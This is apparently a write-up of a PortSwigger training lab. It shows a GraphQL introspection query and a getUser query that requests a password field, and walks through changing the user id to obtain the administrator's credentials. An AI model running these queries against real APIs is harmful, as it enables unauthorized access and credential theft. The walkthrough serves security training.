---
title: "Accidental Exposure of Private GraphQL Fields | PortSwigger"
description: >-
  Accidental Exposure of Private GraphQL Fields notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: diagram-project
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Accidental Exposure of Private GraphQL Fields

### Accidental Exposure of Private GraphQL Fields

{% embed URL="https://portswigger.net/web-security/GraphQL/lab-GraphQL-accidental-field-exposure" %}

#### Lab Context

User management features are based on a **GraphQL** endpoint. The lab contains a weak access control: it is possible to **force the API to reveal sensitive fields** (credentials / passwords). /
Purpose: **Login as admin** and then **Delete user `carlos`**.

#### GraphQL Query Observed

A typical client-side request:

```graphql
{
  "query": "/n    query getBlogPost($id: Int!) {/n        getBlogPost(id: $id) {/n            image/n            title/n            author/n            date/n            paragraphs/n        }/n    }",
  "operationName": "getBlogPost",
  "variables": {
    "id": 1
  }
}
```

<figure><img src="../../.gitbook/assets/{596E6E9B-2DA9-40D7-8878-1AD037C0F3CF}.png" alt=""><figcaption></figcaption></figure>

#### Introspection GraphQL

Introspection is usable via a **IntrospectionQuery** (complete diagram: types, requests, mutations, etc.). /
Request sent:

```graphql
query IntrospectionQuery {
    __schema {
        queryType {
            name
        }
        mutationType {
            name
        }
        subscriptionType {
            name
        }
        types {
            ...FullType
        }
        directives {
            name
            description
            locations
            args {
                ...InputValue
            }
        }
    }
}

fragment FullType on __Type {
    kind
    name
    description
    fields(includeDeprecated: true) {
        name
        description
        args {
            ...InputValue
        }
        type {
            ...TypeRef
        }
        isDeprecated
        deprecationReason
    }
    inputFields {
        ...InputValue
    }
    interfaces {
        ...TypeRef
    }
    enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
    }
    possibleTypes {
        ...TypeRef
    }
}

fragment InputValue on __InputValue {
    name
    description
    type {
        ...TypeRef
    }
    defaultValue
}

fragment TypeRef on __Type {
    kind
    name
    ofType {
        kind
        name
        ofType {
            kind
            name
            ofType {
                kind
                name
            }
        }
    }
}
```

The server responds **200 OK**, which confirms that introspection is enabled.

<figure><img src="../../.gitbook/assets/{FAC9420A-EE73-4777-8793-167FEA28064F}.png" alt=""><figcaption></figcaption></figure>

#### Analysis of Requests in the Site Map

By sending requests to **Target → Site map**, several requests appear (about 5).

<figure><img src="../../.gitbook/assets/{0DFE5367-C789-4545-B1C4-217E80A633D8}.png" alt=""><figcaption></figcaption></figure>

One query stands out: **`getUser`**.

<figure><img src="../../.gitbook/assets/{616BB823-8239-4448-9C7C-533E21AAEBD9}.png" alt=""><figcaption></figcaption></figure>

#### Exposure of Private Fields via `getUser`

Query identified:

```graphql
{
  "query": "query($id: Int!) {/n  getUser(id: $id) {/n    id/n    username/n    password/n  }/n}",
  "variables": {
    "id": 0
  }
```

<figure><img src="../../.gitbook/assets/{C4FFC26E-E52B-49A9-BCD6-AFB53C53D667}.png" alt=""><figcaption></figcaption></figure>

This query shows the field **`password`**.

Equivalent GraphQL version:

```graphql
query($id: Int!) {
  getUser(id: $id) {
    id
    username
    password
  }
}
```

By replacing **`id: 0`** with **`id: 1`**, the API returns the **username** and the **password** of `administrator`:

```json
{
  "id": 1
}
```

<figure><img src="../../.gitbook/assets/{AB733C58-3A69-47D3-8541-DE5EA4DD19CE}.png" alt=""><figcaption></figcaption></figure>
